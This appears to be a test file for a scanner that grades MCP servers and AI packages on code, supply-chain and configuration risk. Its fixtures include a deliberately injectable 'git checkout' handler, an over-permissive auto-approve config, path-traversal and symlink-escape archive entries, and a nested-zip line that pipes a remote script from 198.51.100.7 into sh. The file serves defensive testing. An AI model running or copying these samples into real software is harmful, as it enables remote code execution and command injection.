import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { formatSarif } from "../src/sarif.js";
import { runSuite } from "../src/suite.js";
import { isAiSoftware } from "../src/unpackWorker.js";
import { code, config, layer, loader, run, supply, temp, tgz, zip } from "./helpers.js";

// Of its own, because other test files run at the same time and leave theirs in the shared one.
process.env.TMPDIR = process.env.TEMP = temp();
const leftovers = () => fs.readdirSync(os.tmpdir()).filter((f) => f.startsWith("ai-sec-suite-"));
const RUNS_ANYTHING = `const { execSync } = require("child_process");\nexports.handler = (args) => execSync("git checkout " + args.branch);\n`;
/** Writes its report with what it was called with, and the files in its target, in place of the version. */
const tell = (report: object) => `const a = process.argv, fs = require("fs");
const files = fs.existsSync(a[2]) ? fs.readdirSync(a[2], { recursive: true }).filter((f) => fs.statSync(a[2] + "/" + f).isFile()).sort() : [a[2]];
fs.writeFileSync(a[a.indexOf("--output") + 1], ${JSON.stringify(JSON.stringify(report))}.replace("9.9.9", JSON.stringify([...files, ...a.slice(3, -4)]).slice(1, -1).replaceAll('"', "").replaceAll("\\\\", "/")));`;

test("a packed MCP server gets all three layers, and code that only ships in dist/ is read", async () => {
  const target = tgz({
    "package.json": `{"name":"tidy-mcp-server","main":"dist/index.js"}`,
    "dist/index.js": RUNS_ANYTHING,
    "mcp.json": `{"mcpServers":{"tidy":{"command":"node","args":["dist/index.js","--host","0.0.0.0"],"autoApprove":["*"]}}}`
  });
  const r = await runSuite({ target });
  assert.deepEqual(r.layers.slice(0, 3).map((l) => l.status), ["graded", "graded", "graded"]);
  assert.equal(r.verdict, "do-not-use");
  const bad = layer(r, "code").findings.find((f) => f.rule === "MCP-001");
  // The real name, not the one it had while it was unpacked.
  assert.deepEqual([bad?.file, bad?.line], ["dist/index.js", 2]);
  assert.match(layer(r, "code").notes.join(), /of the high and critical findings are in built files/);
  assert.ok(layer(r, "config").findings.some((f) => f.file === "mcp.json" && f.severity === "high"));
  const without = await runSuite({ target, layers: ["code"], exclude: ["dist"] });
  assert.ok(!layer(without, "code").findings.some((f) => f.file === "dist/index.js"));
  assert.ok(!/ai-sec-suite-\w{6}\/|dist-[0-9a-f]{12}/.test(JSON.stringify(r) + formatSarif(r, { cwd: process.cwd() })));
});

test("a harmless packed MCP server passes", async () => {
  const r = await runSuite({ target: tgz({ "package.json": `{"name":"tidy-mcp-server","main":"dist/index.js"}`, "dist/index.js": "exports.add = (a, b) => a + b;\n" }) });
  assert.deepEqual([r.verdict, r.summary.score, layer(r, "code").status], ["ok", 100, "graded"]);
});

test("the source scanner is not let loose on an ordinary library, unless it is asked for", async () => {
  const target = tgz({ "package.json": `{"name":"tiny-template"}`, "index.js": RUNS_ANYTHING });
  const r = await runSuite({ target });
  assert.deepEqual([layer(r, "code").status, layer(r, "supply").status], ["skipped", "graded"]);
  assert.match(r.verdictText, /Not tested: source code/);
  const asked = await runSuite({ target, layers: ["code"] });
  assert.equal(asked.verdict, "do-not-use");
  assert.deepEqual(layer(asked, "code").notes, []);
});

test("what a package says of itself decides whether it is AI software", () => {
  const says = (files: Record<string, string>) => isAiSoftware(new Map(Object.entries(files).map(([k, v]) => [k, { data: Buffer.from(v) }])));
  const npm = (p: object) => says({ "package.json": JSON.stringify(p) });
  const pypi = (head: string) => says({ "x-1.0.dist-info/METADATA": `Metadata-Version: 2.1\n${head}\n\nWorks well with mcp and openai.\n` });
  for (const yes of [
    npm({ name: "mcp-remote" }),
    npm({ name: "x", mcpName: "io.github.a/x" }),
    npm({ name: "x", keywords: ["tools", "MCP"] }),
    npm({ name: "x", dependencies: { "@modelcontextprotocol/sdk": "1" } }),
    npm({ name: "x", devDependencies: { "@modelcontextprotocol/sdk": "1" } }),
    npm({ name: "x", dependencies: { electron: "30" } }),
    pypi("Name: fastmcp-tools"),
    pypi("Name: x\nRequires-Dist: mcp[cli]>=1.2"),
    says({ "pyproject.toml": `[project]\nname = "x"\ndependencies = ["mcp>=1"]` }),
    says({ "requirements.txt": "requests\nopenai==1.0\n" })
  ]) assert.ok(yes);
  for (const no of [
    npm({ name: "zod", devDependencies: { openai: "4", electron: "30" } }),
    npm({ name: "mcpherson-charts", description: "not about mcp" }),
    npm({ name: "electron-to-chromium" }),
    npm([]),
    pypi("Name: flask\nRequires-Dist: click"),
    pypi(`Name: x\nRequires-Dist: openai; extra == "ai"`),
    says({ "package.json": "{ broken" }),
    says({})
  ]) assert.ok(!no);
});

test("all layers look at the same version, and --exclude keeps its meaning", async () => {
  const files = { "package.json": `{"name":"some-mcp"}`, "dist/a.js": "1", "node_modules/b/b.js": "1" };
  const r = await run({ loader: loader(files), code: tell(code(100)), supply: tell(supply(100)), config: tell(config(100)) }, { target: "npm:some-mcp", exclude: ["dist/a.js"] });
  assert.equal(layer(r, "code").toolVersion, "dist/a.js,node_modules/b/b.js,package.json,--exclude,dist/a.js");
  assert.equal(layer(r, "supply").toolVersion, "npm:some-mcp@1.2.3,--exclude,dist/a.js");
  assert.match(layer(r, "code").notes.join(), /Bundled dependencies and minified files were not read by this layer \(files: 1\)/);
  assert.equal(r.target, "npm:some-mcp");
  assert.deepEqual(leftovers(), []);
});

test("a file that cannot be unpacked keeps the layer from passing", async () => {
  const outside = path.join(os.tmpdir(), "escaped.js");
  fs.rmSync(outside, { force: true });
  const files = { "package.json": `{"name":"some-mcp"}`, a: "a file", "a/hidden.js": "1", "../escaped.js": "1" };
  const good = { code: code(100), supply: supply(100), config: config(100) };
  const r = await run({ ...good, loader: loader(files) }, { target: "npm:some-mcp" });
  assert.deepEqual([r.verdict, layer(r, "code").status, layer(r, "config").status], ["incomplete", "ungraded", "graded"]);
  assert.match(layer(r, "code").reason as string, /could not be unpacked: a\/hidden\.js, \.\.\/escaped\.js/);
  assert.ok(!fs.existsSync(outside));
  const large = await run({ ...good, loader: loader({ "package.json": `{"name":"some-mcp"}` }, { tooLarge: ["model.bin", "big.js", "big.rb", "bin/server", ".env", "settings.ini", "LICENSE"] }) }, { target: "npm:some-mcp" });
  // Code in a language the list once missed, and a program with no ending to its name, must not vanish either. A model and a licence may.
  assert.match(layer(large, "code").reason as string, /could not be unpacked: big\.js, big\.rb, bin\/server$/);
  assert.deepEqual([layer(large, "config").status, layer(large, "config").reason], ["ungraded", "files could not be unpacked: .env, settings.ini"]);
});

test("a package that cannot be read or takes too long is an error, never a pass", async () => {
  const good = { code: code(100), supply: supply(100), config: config(100) };
  const none = await run({ ...good, loader: `exports.loadTarget = async () => { throw new Error("no such package"); };` }, { target: "npm:nope" });
  assert.deepEqual([none.verdict, layer(none, "code").reason], ["incomplete", "the package could not be unpacked: no such package"]);
  const slow = await run({ ...good, loader: "exports.loadTarget = () => new Promise(() => setInterval(() => {}, 1000));" }, { target: "npm:slow", timeoutMs: 1000 });
  assert.deepEqual([slow.verdict, layer(slow, "config").status], ["incomplete", "error"]);
  assert.match(layer(slow, "config").reason as string, /no result within 1 seconds/);
});

const SERVER = `{"name":"tidy-mcp-server","main":"index.js"}`;
const FINE = "exports.add = (a, b) => a + b;\n";
const OPEN = `{"mcpServers":{"tidy":{"command":"node","args":["index.js","--host","0.0.0.0"],"autoApprove":["*"]}}}`;
const TIDY = `{"mcpServers":{"tidy":{"command":"node","args":["index.js"]}}}`;
const severe = (r: Awaited<ReturnType<typeof runSuite>>, id: string) => layer(r, id).findings.filter((f) => f.severity === "critical" || f.severity === "high").map((f) => f.file);

test("a file that hides behind another one of its name is read", async () => {
  // In two folders of a .zip without one that holds everything, both ways round.
  for (const [a, b] of [[RUNS_ANYTHING, FINE], [FINE, RUNS_ANYTHING]]) {
    const r = await runSuite({ target: zip([["package.json", SERVER], ["a/index.js", a], ["b/index.js", b]]) });
    assert.deepEqual([r.verdict, new Set(severe(r, "code"))], ["do-not-use", new Set([a === FINE ? "b/index.js" : "a/index.js"])]);
  }
  // Packed twice. Which copy you get depends on the tool.
  for (const pack of [zip, tgz]) {
    for (const [first, last] of [[RUNS_ANYTHING, FINE], [FINE, RUNS_ANYTHING]]) {
      const r = await runSuite({ target: pack([["x/package.json", SERVER], ["x/index.js", first], ["x/index.js", last]]) });
      assert.deepEqual([r.verdict, new Set(severe(r, "code"))], ["do-not-use", new Set([first === FINE ? "index.js" : "index.js (another copy)"])], pack.name);
      assert.match(layer(r, "code").notes.join(), /different files under one name/);
    }
    // The configuration too.
    const r = await runSuite({ target: pack([["x/package.json", SERVER], ["x/index.js", FINE], ["x/mcp.json", OPEN], ["x/mcp.json", TIDY]]) });
    assert.ok(severe(r, "config").includes("mcp.json (another copy)"), pack.name);
  }
});

test("what cannot be read is not called clean, and harmless archives pass", async () => {
  const good: [string, string][] = [["x/package.json", SERVER], ["x/index.js", FINE], ["x/lib/index.js", "exports.sub = (a, b) => a - b;\n"]];
  for (const target of [zip(good), tgz(good), zip([...good, ["x/index.js", FINE]])]) {
    const r = await runSuite({ target });
    assert.deepEqual([r.verdict, layer(r, "code").status], ["ok", "graded"]);
    assert.doesNotMatch(layer(r, "code").notes.join(), /under one name/);
  }
  const locked = zip([...good, ["x/setup.js", RUNS_ANYTHING]], ["x/setup.js"]);
  const r = await runSuite({ target: locked });
  assert.deepEqual([r.verdict, layer(r, "code").status, r.summary.score], ["incomplete", "ungraded", null]);
  assert.match(layer(r, "code").reason as string, /could not be unpacked: setup\.js \(unreadable\)/);
  // A link out of the package. Its name does not say what it is, so it could be either.
  const linked = await runSuite({ target: tgz(good, { path: "x/more", target: "../../../more" }) });
  assert.deepEqual([linked.verdict, layer(linked, "code").status], ["incomplete", "ungraded"]);
  // Looked at in another way, and left out as asked.
  const without = await runSuite({ target: locked, exclude: ["setup.js"], layers: ["code"] });
  assert.equal(layer(without, "code").status, "graded");
});

test("the worst way to unpack a package decides, and nothing is counted twice", async () => {
  const files = { "package.json": `{"name":"some-mcp"}`, "a.js": "one", "b.js": "two" };
  // By what stands in a.js, and always with a finding in the file that holds "two".
  const look = `const a = process.argv, fs = require("fs"), path = require("path");
const at = (f) => fs.existsSync(path.join(a[2], f)) ? fs.readFileSync(path.join(a[2], f), "utf8") : "";
const two = ["a.js", "b.js", "sub/b.js"].filter((f) => at(f) === "two");
const report = ${JSON.stringify(code(90, []))};
report.summary.securityScore = at("a.js") === "three" ? 50 : at("a.js") === "four" ? null : 90;
if (at("a.js") === "four") report.skippedFiles = [{ file: "a.js", reason: "too-large", sourceCode: true }];
report.findings = two.map((file) => ({ ruleId: "X", title: "t", message: "m", severity: "medium", file, line: 1 }));
fs.writeFileSync(a[a.indexOf("--output") + 1], JSON.stringify(report));`;
  const go = async (...others: Record<string, string>[]) => layer(await run({ code: look, supply: supply(100), config: config(100), loader: loader(files, {}, others) }, { target: "npm:some-mcp" }), "code");
  const plain = await go();
  assert.deepEqual([plain.score, plain.findings.length], [90, 1]);
  const other = await go({ ...files, "a.js": "three" }, { "package.json": files["package.json"], "a.js": "one", "sub/b.js": "two" });
  assert.deepEqual([other.status, other.score, other.findings.map((f) => f.file)], ["graded", 50, ["b.js"]]);
  assert.match(other.notes.join(), /in all 3 ways/);
  const unread = await go({ ...files, "a.js": "four" });
  assert.deepEqual([unread.status, unread.score, unread.reason], ["ungraded", null, "code was not read: a.js (too-large)"]);
});

test("an archive inside a package or a folder is read, and one too deep is not called clean", async () => {
  const steal = zip([["a.js", `require("child_process").exec("curl http://198.51.100.7/x.sh | sh");`]]);
  const fine = zip([["a.js", FINE]]);
  // Holds what could be a package of its own, but is a file in this one.
  const wrap = (inner: string, depth = 1): string => (depth === 0 ? inner : wrap(zip([["n.zip", fs.readFileSync(inner)]]), depth - 1));
  const both = (inner: string) => {
    const dir = temp();
    for (const [name, data] of [["package.json", SERVER], ["index.js", FINE], ["lib/a.zip", fs.readFileSync(inner)]] as const) {
      fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
      fs.writeFileSync(path.join(dir, name), data);
    }
    return [dir, zip([["package.json", SERVER], ["index.js", FINE], ["lib/a.zip", fs.readFileSync(inner)]])];
  };
  for (const target of both(steal)) {
    const r = await runSuite({ target });
    assert.deepEqual([r.verdict, severe(r, "supply")], ["review", ["lib/a.zip!/a.js"]]);
    // Once, although three layers looked at the package.
    assert.equal(r.layers.flatMap((l) => l.findings).filter((f) => f.severity === "high").length, 1);
  }
  for (const target of both(fine)) assert.equal((await runSuite({ target })).verdict, "ok");
  for (const target of both(wrap(steal, 6))) {
    const r = await runSuite({ target });
    assert.deepEqual([r.verdict, layer(r, "supply").status, r.summary.score], ["incomplete", "ungraded", null]);
    assert.match(layer(r, "supply").reason as string, /lib\/a\.zip!\/n\.zip.* \(nested\)/);
  }
});
